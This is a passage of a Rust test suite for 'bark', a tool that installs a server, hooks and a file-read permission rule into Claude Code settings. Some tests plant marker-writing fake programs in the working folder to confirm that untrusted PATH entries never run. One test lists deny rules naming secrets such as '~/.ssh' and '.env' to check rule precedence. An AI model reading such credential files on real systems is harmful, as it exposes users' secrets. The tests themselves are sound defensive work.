    assert_eq!(code, Some(0), "{said}");
    assert!(said.contains("also runs bark"), "{said}");

    // There is no Claude Code, and nothing is to do: nobody misses it.
    fs::write(user.servers(), server.to_string()).unwrap();
    fs::write(user.settings(), settings.to_string()).unwrap();
    assert_eq!(shows(&user), same);
    // It is missed where the server has to change: one sentence, and that is no fault. And where the files
    // cannot be read: what they hold is nothing to somebody without a Claude Code.
    let absent = "bark finds no Claude Code: `claude` is not on the PATH.\n";
    fs::write(user.servers(), old.to_string()).unwrap();
    assert_eq!(shows(&user), (Some(4), absent.to_owned()));
    fs::remove_file(user.servers()).unwrap();
    assert_eq!(shows(&user), (Some(4), absent.to_owned()));
    fs::write(user.servers(), server.to_string()).unwrap();
    fs::write(user.settings(), "[").unwrap();
    assert_eq!(shows(&user), (Some(4), absent.to_owned()));
    // Nor is HOME, without which the files are not found. It comes before all else.
    let mut command = Command::new(PROGRAM);
    command.args(["--bark", "/somewhere/dog", "setup"]);
    let ran = run(command.env_clear().env("PATH", "/nowhere"));
    assert_eq!((ran.status.code(), ran.stdout), (Some(4), absent.into()));
    // A file of that name that cannot be run is no Claude Code either.
    fs::write(user.root.path().join("bin/claude"), "").unwrap();
    assert_eq!(shows(&user), (Some(4), absent.to_owned()));
    // Nor one that lies in the folder where this runs, which an empty part of the PATH stands for. Nor any
    // without a PATH. And none of them is started when somebody writes.
    let folder = user.root.path().join("project");
    fs::create_dir(&folder).unwrap();
    // Without `touch`: the PATH of these runs has no folder of the system.
    write_program(&folder.join("claude"), "#!/bin/sh\n: > started\n");
    fs::remove_file(user.servers()).unwrap();
    fs::write(user.settings(), "{}").unwrap();
    for path in [
        Some(":/nowhere::/nowhere/bin:"),
        Some(".:/nowhere"),
        Some(""),
        None,
    ] {
        for args in [&["--write"][..], &["--remove"]] {
            let mut command = Command::new(PROGRAM);
            command.args(["--bark", BARK, "setup"]).args(args);
            command
                .current_dir(&folder)
                .env("HOME", &user.home)
                .env_remove("CLAUDE_CONFIG_DIR");
            match path {
                Some(path) => command.env("PATH", path),
                None => command.env_remove("PATH"),
            };
            let ran = run(&mut command);
            let done = match args {
                // There is nothing of bark's to take out, and no Claude Code: no fault, and bark is told so.
                ["--remove"] => 4,
                _ => 1,
            };
            assert_eq!(ran.status.code(), Some(done), "{path:?} {args:?}: {ran:?}");
            assert!(!folder.join("started").exists(), "{path:?} {args:?}");
        }
        let mut command = Command::new(PROGRAM);
        command.args(["--bark", BARK, "setup"]).current_dir(&folder);
        command
            .env("HOME", &user.home)
            .env_remove("CLAUDE_CONFIG_DIR");
        match path {
            Some(path) => command.env("PATH", path),
            None => command.env_remove("PATH"),
        };
        let ran = run(&mut command);
        assert_eq!(ran.status.code(), Some(4), "{path:?}: {ran:?}");
    }
    // With a Claude Code that a full path names, that file is started, wherever it comes in the PATH.
    let theirs = user.root.path().join("asked");
    user.claude(&format!(": > '{}'\n{CLAUDE}", display(&theirs)));
    let mut command = Command::new(PROGRAM);
    command.args(["--bark", BARK, "setup", "--write"]);
    command
        .current_dir(&folder)
        .env("HOME", &user.home)
        .env_remove("CLAUDE_CONFIG_DIR")
        .env("BARK_DATA_DIR", "not a full path");
    let path = format!(":.:{}", display(&user.root.path().join("bin")));
    let ran = run(command.env("PATH", path));
    // It came as far as the node, which this test has none for.
    let why = String::from_utf8(ran.stderr).unwrap();
    assert!(why.contains("bark does not find its folders"), "{why}");
    assert!(theirs.exists());
    assert!(!folder.join("started").exists());
}

/// Then `--write` puts bark there and says that no session can be woken. Whoever only asks hears it before.
#[test]
fn showing_says_when_all_hooks_are_turned_off() {
    let user = User::new();
    fs::write(user.settings(), r#"{"disableAllHooks": true}"#).unwrap();
    let file = display(&user.settings());
    let ran = user.setup(BARK, &[]);
    assert_eq!(ran.status.code(), Some(0), "{ran:?}");
    let plan = String::from_utf8(ran.stdout).unwrap();
    let off = format!("\nNo session can be woken as long as {file} has `disableAllHooks`.\n");
    assert!(plan.ends_with(&off), "{plan}");

    // With all of it there, as `--write` leaves it.
    let why = user.fails(&["--write"]);
    assert!(why.contains("no session can be woken"), "{why}");
    let ran = user.setup(BARK, &[]);
    assert_eq!(ran.status.code(), Some(3), "{ran:?}");
    let same = format!(
        "bark is already in Claude Code, but no session can be woken: {file} has `disableAllHooks`.\n"
    );
    assert_eq!(String::from_utf8(ran.stdout).unwrap(), same);
}

/// Claude Code 2.1.358 was seen to keep its servers in `.config.json` of its folder, an older name, whenever that
/// is a file: also behind a link, and whatever it holds. Then it does not look at `.claude.json`. A folder of that
/// name, or a link to nothing, is as none.
#[test]
fn an_older_file_for_the_servers_is_the_one_that_counts() {
    let entry = |command: &str| {
        let server = json!({"type": "stdio", "command": command, "args": ["mcp"], "env": {}});
        json!({"mcpServers": {"bark": server}}).to_string()
    };
    let other = "/other/bark";
    let old = |user: &User| user.home.join(".claude/.config.json");

    // In the older one the server is there, and in the other one it is not. Only the hooks are missing.
    let user = User::new();
    fs::write(old(&user), entry(BARK)).unwrap();
    fs::write(user.servers(), entry(other)).unwrap();
    let plan = user.works(BARK, &[]);
    assert!(
        plan.contains("bark needs hooks and a rule in Claude Code"),
        "{plan}"
    );

    // The other way round, also behind a link.
    fs::remove_file(old(&user)).unwrap();
    let file = user.root.path().join("elsewhere.json");
    fs::write(&file, entry(other)).unwrap();
    symlink(&file, old(&user)).unwrap();
    fs::write(user.servers(), entry(BARK)).unwrap();
    let plan = user.works(BARK, &[]);
    let replaces = format!(
        "It would replace the server `bark` in {}, which starts {other}.",
        old(&user).display()
    );
    assert!(plan.contains(&replaces), "{plan}");

    // Not a file: the usual one counts.
    fs::remove_file(old(&user)).unwrap();
    symlink("nowhere", old(&user)).unwrap();
    let plan = user.works(BARK, &[]);
    assert!(
        plan.contains("bark needs hooks and a rule in Claude Code"),
        "{plan}"
    );
    fs::remove_file(old(&user)).unwrap();
    fs::create_dir(old(&user)).unwrap();
    let plan = user.works(BARK, &[]);
    assert!(
        plan.contains("bark needs hooks and a rule in Claude Code"),
        "{plan}"
    );

    // It is looked for in the folder that somebody gave Claude Code, too.
    let own = user.root.path().join("own");
    fs::create_dir(&own).unwrap();
    fs::write(own.join(".config.json"), entry(BARK)).unwrap();
    let ran = run(user.command(BARK, &[]).env("CLAUDE_CONFIG_DIR", &own));
    let plan = String::from_utf8(ran.stdout).unwrap();
    assert!(
        plan.contains("bark needs hooks and a rule in Claude Code"),
        "{plan}"
    );
}

/// A `claude` may be a script that starts another program by its name, such as `node`. Where the `PATH` has a part
/// that is no full path, that would be taken from the folder where somebody stands, which may be the repository of
/// somebody else.
#[test]
fn claude_does_not_start_what_lies_in_the_folder_where_somebody_stands() {
    let user = User::new();
    let bin = user.root.path().join("bin");
    write_program(
        &bin.join("claude"),
        &format!("#!/usr/bin/env zebra-node\n{CLAUDE}\n"),
    );
    write_program(&bin.join("zebra-node"), "#!/bin/sh\nexec /bin/sh \"$@\"\n");
    let here = user.root.path().join("project");
    fs::create_dir_all(here.join("sub")).unwrap();
    let started = user.root.path().join("started");
    let planted = format!("#!/bin/sh\necho > '{}'\n", started.display());
    write_program(&here.join("zebra-node"), &planted);
    write_program(&here.join("sub/zebra-node"), &planted);
    let entry = json!({"mcpServers": {"bark": {"command": BARK, "args": ["mcp"]}}});
    for part in ["", ".", "sub"] {
        fs::write(user.servers(), entry.to_string()).unwrap();
        let mut command = user.command(BARK, &["--remove"]);
        command
            .current_dir(&here)
            .env("PATH", format!("{part}:{}:/usr/bin:/bin", bin.display()));
        let ran = run(&mut command);
        assert!(ran.status.success(), "{part:?}: {ran:?}");
        assert!(!started.exists(), "{part:?}");
        let kept = fs::read_to_string(user.servers()).unwrap();
        assert_eq!(kept, "{\"mcpServers\":{}}\n", "{part:?}");
    }
}

/// Such a folder is meant from where somebody stands, and `claude` is started elsewhere.
#[test]
fn a_folder_of_claude_code_that_is_no_full_path_stays_the_same_one() {
    let user = User::new();
    user.claude("echo '{\"mcpServers\":{}}' > \"${CLAUDE_CONFIG_DIR:-$HOME}/.claude.json\"");
    let entry = json!({"mcpServers": {"bark": {"command": BARK, "args": ["mcp"]}}});
    for (name, file) in [
        ("CLAUDE_CONFIG_DIR", "own/.claude.json"),
        ("HOME", "own/.claude.json"),
    ] {
        let here = user.root.path().join(name);
        fs::create_dir_all(here.join("own/.claude")).unwrap();
        fs::write(here.join(file), entry.to_string()).unwrap();
        let mut command = user.command(BARK, &["--remove"]);
        let ran = run(command.current_dir(&here).env(name, "own"));
        assert!(ran.status.success(), "{name}: {ran:?}");
        let kept = fs::read_to_string(here.join(file)).unwrap();
        assert_eq!(kept, "{\"mcpServers\":{}}\n", "{name}");
    }
}

const DOES: &str = "It lets sessions read files that other agents sent them, without asking you. It allows no writing, and \
    nothing outside of that folder. Without it a session stops at a question when it gets a file, and reads no mail until you \
    answer.\n";
/// What `--write` says where the server was there already.
const DONE: &str = "bark is in Claude Code now. Its node runs, and new sessions can be woken.\nSessions that were open before must \
    be started again.\n";
const ASKS: &str = "A session may stop and ask you before it reads a file that another agent sent.";

/// Whoever had bark before there was such a rule hears what is missing and what comes of it.
#[test]
fn where_only_the_rule_is_missing_the_plan_is_about_it_alone() {
    let user = User::new();
    user.before_the_rule();
    let entry = json!({"permissions": {"allow": [user.rule()]}});
    let file = display(&user.settings());
    let plan = format!(
        "bark needs a rule in Claude Code. Nothing has changed yet.\n\nThe rule, in {file}:\n\n{entry:#}\n\n{DOES}"
    );
    let before = user.has();
    assert_eq!(user.works(BARK, &[]), plan);
    assert_eq!(user.has(), before);

    let _node = user.node();
    assert_eq!(user.works(BARK, &["--write"]), DONE);
    let mut after = before.clone();
    after["permissions"] = entry["permissions"].clone();
    assert_eq!(user.has(), after);
    let ran = user.setup(BARK, &[]);
    assert_eq!(ran.status.code(), Some(3), "{ran:?}");
    // bark was there before, so there is no copy from before bark.
    assert!(!user.home.join(".claude/settings.json.before-bark").exists());

    user.works(BARK, &["--remove"]);
    assert_eq!(user.has(), json!({}));
}

/// The list is the user's own.
#[test]
fn the_rule_goes_to_the_end_and_comes_out_again_and_nothing_else_moves() {
    let user = User::new();
    let theirs = r#"{
  "zebra": 1,
  "permissions": {
    "deny": [
      "Read(./.env)"
    ],
    "allow": [
      "Bash(z)",
      "Bash(a)",
      7
    ],
    "defaultMode": "plan"
  },
  "alpha": 2
}
"#;
    fs::write(user.settings(), theirs).unwrap();
    user.setup(BARK, &["--write"]);
    let allow = &user.has()["permissions"]["allow"];
    assert_eq!(*allow, json!(["Bash(z)", "Bash(a)", 7, user.rule()]));
    user.works(BARK, &["--remove"]);
    assert_eq!(fs::read_to_string(user.settings()).unwrap(), theirs);
}

#[test]
fn permissions_that_are_not_as_expected_stay_and_the_rest_goes_in_without_the_rule() {
    for odd in [
        json!({"permissions": {"allow": "zebra"}}),
        json!({"permissions": ["zebra"]}),
        json!({"permissions": null}),
    ] {
        let user = User::new();
        fs::write(user.settings(), odd.to_string()).unwrap();
        let why = format!(
            "bark adds no rule for the files that other agents send: the `permissions` in {} are not an object in which `allow` is \
            a list. {ASKS}\n",
            display(&user.settings())
        );
        let plan = user.works(BARK, &[]);
        assert!(plan.contains("bark needs a server and hooks in"), "{plan}");
        assert!(plan.ends_with(&why), "{plan}");
        user.setup(BARK, &["--write"]);
        let mut has = user.has();
        assert!(has["hooks"]["Stop"].is_array());
        has.as_object_mut().unwrap().remove("hooks");
        assert_eq!(has, odd);
        let ran = user.setup(BARK, &[]);
        assert_eq!(ran.status.code(), Some(3), "{ran:?}");
        let said = String::from_utf8(ran.stdout).unwrap();
        assert_eq!(said, format!("bark is already in Claude Code.\n{why}"));
        user.works(BARK, &["--remove"]);
        assert_eq!(user.has(), odd);
    }
}

/// Then no session can be said to read.
#[test]
fn a_rule_of_the_user_that_goes_before_it_is_named_by_its_key() {
    let user = User::new();
    let file = display(&user.settings());
    let data = format!(
        "{}/bark/data",
        user.root.path().canonicalize().unwrap().display()
    );
    let upper = data.to_uppercase();
    for (rule, goes_before) in [
        ("Read".to_owned(), true),
        ("Read(*)".into(), true),
        ("*".into(), true),
        ("Read(//**)".into(), true),
        (format!("Read(/{data}/**)"), true),
        (format!("Read(/{data})"), true),
        (format!("Read(/{upper}/**)"), true),
        (format!("Read(/{data}/fil*/**)"), true),
        (format!("Read(/{data}/files/*)"), true),
        // Only some of it, but of this very folder.
        (format!("Read(/{data}/files/**/*.pem)"), true),
        // Seen in Claude Code 2.1.358: these two mean nothing to it.
        (format!("Read(/{data}/files-{{old,new}}/**)"), false),
        ("Read(//**/*.{pem,key})".into(), false),
        ("Read(//**/data/**)".into(), true),
        ("Read(//**/*.txt)".into(), false),
        ("Read(//**/.env)".into(), false),
        ("Read(~/.ssh/**)".into(), false),
        ("Read(~/**)".into(), false),
        (format!("Read(/{data}/files-old/**)"), false),
        (format!("Read({data}/**)"), false),
        ("Read(./.env)".into(), false),
        ("Read(**)".into(), false),
        ("Edit(//**)".into(), false),
        ("Bash".into(), false),
    ] {
        for key in ["deny", "ask"] {
            let settings = json!({"permissions": {key: [rule], "allow": [user.rule()]}});
            fs::write(user.settings(), settings.to_string()).unwrap();
            let note = format!(
                "A rule of yours under `{key}` in {file} goes before the one of bark, and may be about the same folder. {ASKS}\n"
            );
            let said = user.works(BARK, &[]);
            assert_eq!(said.ends_with(&note), goes_before, "{rule}: {said}");
            assert_eq!(said.contains("goes before"), goes_before, "{rule}: {said}");
            // `--remove` is about what is bark's.
            assert!(!user.works(BARK, &["--remove"]).contains("goes before"));
        }
    }
    // Where the data is in the home, `~` leads there.
    let home = user.root.path().join("bark");
    let settings = json!({"permissions": {"deny": ["Read(~/data/**)"]}});
    fs::create_dir_all(home.join(".claude")).unwrap();
    fs::write(home.join(".claude/settings.json"), settings.to_string()).unwrap();
    let ran = run(user.command(BARK, &[]).env("HOME", &home));
    let said = String::from_utf8(ran.stdout).unwrap();
    assert!(said.contains("under `deny`"), "{said}");
}

/// The rest of bark goes in as before, and the plan does not stay for ever.
#[test]
fn a_folder_that_no_rule_can_name_gets_none_and_it_says_why() {
    for (name, what) in [
        ("a?b", "a `?` in it"),
        (r"a\b", r"a `\` in it"),
        ("a /b", "a name in it that ends with a dot or white space"),
        ("a.", "a name in it that ends with a dot or white space"),
        ("a\t/b", "a name in it that ends with a dot or white space"),
        (
            "a\u{a0}/b",
            "a name in it that ends with a dot or white space",
        ),
        (
            "a\u{feff}/b",
            "a name in it that ends with a dot or white space",
        ),
        ("a~1", "a `~` before a digit in it"),
    ] {
        let user = User::new();
        user.before_the_rule();
        let data = user.root.path().canonicalize().unwrap().join(name);
        let run = |args: &[&str]| run(user.command(BARK, args).env("BARK_DATA_DIR", &data));
        let why = format!("has {what}, which no rule of Claude Code can name. {ASKS}\n");
        let ran = run(&[]);
        assert_eq!(ran.status.code(), Some(3), "{ran:?}");
        let said = String::from_utf8(ran.stdout).unwrap();
        let start = "bark is already in Claude Code.\nbark adds no rule for the files that other agents send: ";
        assert!(said.starts_with(start), "{said}");
        assert!(said.ends_with(&why), "{said}");
        run(&["--write"]);
        assert_eq!(user.has().get("permissions"), None);
        // bark never wrote such a line, so this is the user's own.
        let theirs = json!({"allow": [format!("Read(/{}/files/**)", data.display())]});
        let mut settings = user.has();
        settings["permissions"] = theirs.clone();
        fs::write(user.settings(), settings.to_string()).unwrap();
        for args in [&["--write"][..], &["--remove"]] {
            let ran = run(args);
            let said = String::from_utf8(ran.stdout).unwrap();
            assert!(!said.contains("is out now"), "{said}");
            assert_eq!(user.has()["permissions"], theirs);
        }
    }
}

#[test]
fn letters_that_stand_for_more_get_a_backslash_in_the_rule() {
    let user = User::new();
    user.before_the_rule();
    let root = user.root.path().canonicalize().unwrap();
    let data = root.join("a*b [c] (d) añil/bark");
    run(user.command(BARK, &["--write"]).env("BARK_DATA_DIR", data));
    let rule = format!(
        r"Read(/{}/a\*b \[c\] (d) añil/bark/files/**)",
        root.display()
    );
    assert_eq!(user.has()["permissions"], json!({"allow": [rule]}));
}

/// Claude Code goes by the real path of a file, and so does `inbox`.
#[test]
fn the_rule_names_the_real_folder_and_an_older_one_is_named_and_stays() {
    let user = User::new();
    user.before_the_rule();
    let root = user.root.path().canonicalize().unwrap();
    fs::create_dir_all(root.join("disk/bark")).unwrap();
    symlink(root.join("disk"), root.join("share")).unwrap();
    let write = |data: &str| {
        let data = root.join(data);
        run(user.command(BARK, &["--write"]).env("BARK_DATA_DIR", data))
    };
    write("share//bark");
    let old = format!("Read(/{}/disk/bark/files/**)", root.display());
    assert_eq!(user.has()["permissions"], json!({"allow": [old]}));
    // Whoever moves the data gets a new one.
    let stays = format!(
        "This rule in {} may be an older one of bark's. It stays: take it out by hand if it is. '{old}'\n",
        display(&user.settings())
    );
    let plan = user.works(BARK, &[]);
    assert!(plan.contains("bark needs a rule in"), "{plan}");
    assert!(plan.ends_with(&stays), "{plan}");
    user.setup(BARK, &["--write"]);
    assert_eq!(
        user.has()["permissions"],
        json!({"allow": [old, user.rule()]})
    );
    let said = user.works(BARK, &["--remove"]);
    let first = "bark's server and hooks are out of Claude Code. Sessions that are open now keep it until they end.\n";
    assert_eq!(said, format!("{first}{stays}"));
    let left = json!({"permissions": {"allow": [old]}});
    assert_eq!(user.has(), left);
    let first = "bark has no server and no hooks in Claude Code.\n";
    assert_eq!(user.works(BARK, &["--remove"]), format!("{first}{stays}"));
    assert_eq!(user.has(), left);
}

/// The rule was for a folder of bark's own. What a link there leads to, nobody said yes to.
#[test]
fn a_rule_that_is_there_goes_when_its_folder_is_a_link_now() {
    let root = |user: &User| user.root.path().canonicalize().unwrap();
    let with_link = || {
        let user = User::new();
        user.before_the_rule();
        user.setup(BARK, &["--write"]);
        assert_eq!(user.has()["permissions"], json!({"allow": [user.rule()]}));
        let config = root(&user).join("bark/config");
        fs::create_dir_all(&config).unwrap();
        let data = root(&user).join("bark/data");
        fs::create_dir_all(&data).unwrap();
        symlink(config, data.join("files")).unwrap();
        user
    };
    let user = with_link();
    let file = display(&user.settings());
    let why = format!(
        "bark adds no rule for the files that other agents send: {} is a link, which may lead anywhere. {ASKS}\n",
        display(&root(&user).join("bark/data/files"))
    );
    let entry = json!({"permissions": {"allow": [user.rule()]}});
    let plan = format!(
        "bark has a rule in Claude Code that has to go. Nothing has changed yet.\n\nThe rule that would go from {file}, where \
        bark put it:\n\n{entry:#}\n{why}"
    );
    assert_eq!(user.works(BARK, &[]), plan);
    assert_eq!(reads(&user), "has to go\n");
    let _node = user.node();
    let out = format!("The one that was in {file} is out now.\n");
    assert_eq!(user.works(BARK, &["--write"]), format!("{DONE}{why}{out}"));
    assert_eq!(user.has().get("permissions"), None);
    let ran = user.setup(BARK, &[]);
    assert_eq!(ran.status.code(), Some(3), "{ran:?}");
    let said = String::from_utf8(ran.stdout).unwrap();
    assert_eq!(said, format!("bark is already in Claude Code.\n{why}"));

    let user = with_link();
    let said = user.works(BARK, &["--remove"]);
    assert!(
        said.starts_with("bark is no longer in Claude Code."),
        "{said}"
    );
    assert_eq!(user.has(), json!({}));
}

/// `bark status` names the commands that show such a rule and take it out. They need no `claude` for it, and do nothing else then.
#[test]
fn a_rule_that_has_to_go_goes_without_a_claude() {
    let none = "bark finds no Claude Code: `claude` is not on the PATH.";
    let user = User::new();
    fs::remove_file(user.root.path().join("bin/claude")).unwrap();
    let theirs = json!({"model": "opus", "permissions": {"allow": ["Bash(ls)", user.rule()]}});
    fs::write(user.settings(), theirs.to_string()).unwrap();
    // As long as the folder is bark's own, there is nothing to say but that.
    let shown = |user: &User| {
        let ran = user.setup(BARK, &[]);
        assert!(ran.stderr.is_empty(), "{ran:?}");
        (String::from_utf8(ran.stdout).unwrap(), ran.status.code())
    };
    assert_eq!(shown(&user), (format!("{none}\n"), Some(4)));

    let root = user.root.path().canonicalize().unwrap();
    for folder in ["bark/config", "bark/data"] {
        fs::create_dir_all(root.join(folder)).unwrap();
    }
    symlink(root.join("bark/config"), root.join("bark/data/files")).unwrap();
    assert_eq!(reads(&user), "has to go\n");
    let (said, code) = shown(&user);
    assert_eq!(code, Some(0), "{said}");
    let first = "bark has a rule in Claude Code that has to go. Nothing has changed yet.\n\nThe rule that would go from ";
    assert!(said.starts_with(first), "{said}");
    assert!(
        said.contains(&user.rule()) && said.ends_with(&format!("\n{none}\n")),
        "{said}"
    );
    assert!(
        !said.contains("hooks") && !said.contains("mcp add"),
        "{said}"
    );

    let ran = user.setup(BARK, &["--write"]);
    assert_eq!(ran.status.code(), Some(4), "{ran:?}");
    assert!(ran.stderr.is_empty(), "{ran:?}");
    let said = String::from_utf8(ran.stdout).unwrap();
    let out = format!(
        "The one that was in {} is out now.\n",
        display(&user.settings())
    );
    assert!(
        said.ends_with(&format!("{out}{none} Nothing else changed.\n")),
        "{said}"
    );
    assert_eq!(
        user.has(),
        json!({"model": "opus", "permissions": {"allow": ["Bash(ls)"]}})
    );
    assert!(!user.servers().exists());
    // The copy is for settings from before bark, and these are not.
    let copy = user.settings().with_file_name("settings.json.before-bark");
    assert!(!copy.exists());
    assert_eq!(reads(&user), "\n");
    assert_eq!(shown(&user), (format!("{none}\n"), Some(4)));
    // And from then on `--write` is a fault as before.
    assert!(user.fails(&["--write"]).contains("so nothing changed"));
}

/// Then it says that nothing else changed, so bark's hooks stay too.
#[test]
fn hooks_that_are_there_stay_when_only_the_rule_goes() {
    let user = User::new();
    user.before_the_rule();
    user.setup(BARK, &["--write"]);
    let mut left = user.has();
    assert!(left["hooks"].is_object() && left["permissions"].is_object());
    fs::write(user.servers(), "{\"mcpServers\":{}}").unwrap();
    fs::remove_file(user.root.path().join("bin/claude")).unwrap();
    let data = user.root.path().join("bark/data");
    fs::create_dir_all(&data).unwrap();
    symlink(&user.home, data.join("files")).unwrap();
    let ran = user.setup(BARK, &["--write"]);
    assert_eq!(ran.status.code(), Some(4), "{ran:?}");
    left.as_object_mut().unwrap().remove("permissions");
    assert_eq!(user.has(), left);
    let copy = user.settings().with_file_name("settings.json.before-bark");
    assert!(!copy.exists());
}

/// Where it cannot go, it is a fault, and the file is as it was.
#[test]
fn a_rule_that_has_to_go_and_cannot_is_a_fault_without_a_claude_too() {
    let user = User::new();
    fs::remove_file(user.root.path().join("bin/claude")).unwrap();
    let theirs = json!({"permissions": {"allow": [user.rule()]}}).to_string();
    fs::write(user.settings(), &theirs).unwrap();
    let root = user.root.path().canonicalize().unwrap();
    fs::create_dir_all(root.join("bark/data")).unwrap();
    symlink(&root, root.join("bark/data/files")).unwrap();
    let folder = user.home.join(".claude");
    fs::set_permissions(&folder, Permissions::from_mode(0o500)).unwrap();
    let why = user.fails(&["--write"]);
    fs::set_permissions(&folder, Permissions::from_mode(0o700)).unwrap();
    assert!(why.contains("cannot write"), "{why}");
    assert!(!why.contains("is out now"), "{why}");
    assert_eq!(fs::read_to_string(user.settings()).unwrap(), theirs);
}

/// What `bark status` hears.
fn reads(user: &User) -> String {
    let mut command = user.command(BARK, &[]);
    let mut asked = Command::new(PROGRAM);
    asked.args(["--bark", BARK, "reads"]).env_clear();
    for (name, value) in command.env("LANG", "C").get_envs() {
        if let Some(value) = value {
            asked.env(name, value);
        }
    }
    let ran = run(&mut asked);
    assert!(ran.status.success() && ran.stderr.is_empty(), "{ran:?}");
    String::from_utf8(ran.stdout).unwrap()
}

/// `bark status` asks for one word, and shows only what it knows.
#[test]
fn it_says_in_a_word_whether_sessions_can_read() {
    let user = User::new();
    let reads = || reads(&user);
    // Not where bark is not in.
    assert_eq!(reads(), "\n");
    user.before_the_rule();
    assert_eq!(reads(), "no rule\n");
    user.setup(BARK, &["--write"]);
    assert_eq!(reads(), "free\n");
    let mut settings = user.has();
    // As much as setup reads.
    settings["long"] = "zebra".repeat(1024 * 1024).into();
    fs::write(user.settings(), settings.to_string()).unwrap();
    assert_eq!(reads(), "free\n");
    settings.as_object_mut().unwrap().remove("long");
    settings["permissions"]["ask"] = json!(["Read"]);
    fs::write(user.settings(), settings.to_string()).unwrap();
    assert_eq!(reads(), "asks\n");
    fs::write(user.settings(), "[").unwrap();
    assert_eq!(reads(), "\n");
    fs::remove_file(user.settings()).unwrap();
    assert_eq!(reads(), "no rule\n");
    // `--write` could not add it.
    let folder = user.home.join(".claude");
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o500)).unwrap();
    let said = reads();
    fs::set_permissions(&folder, fs::Permissions::from_mode(0o700)).unwrap();
    assert_eq!(said, "asks\n");
}
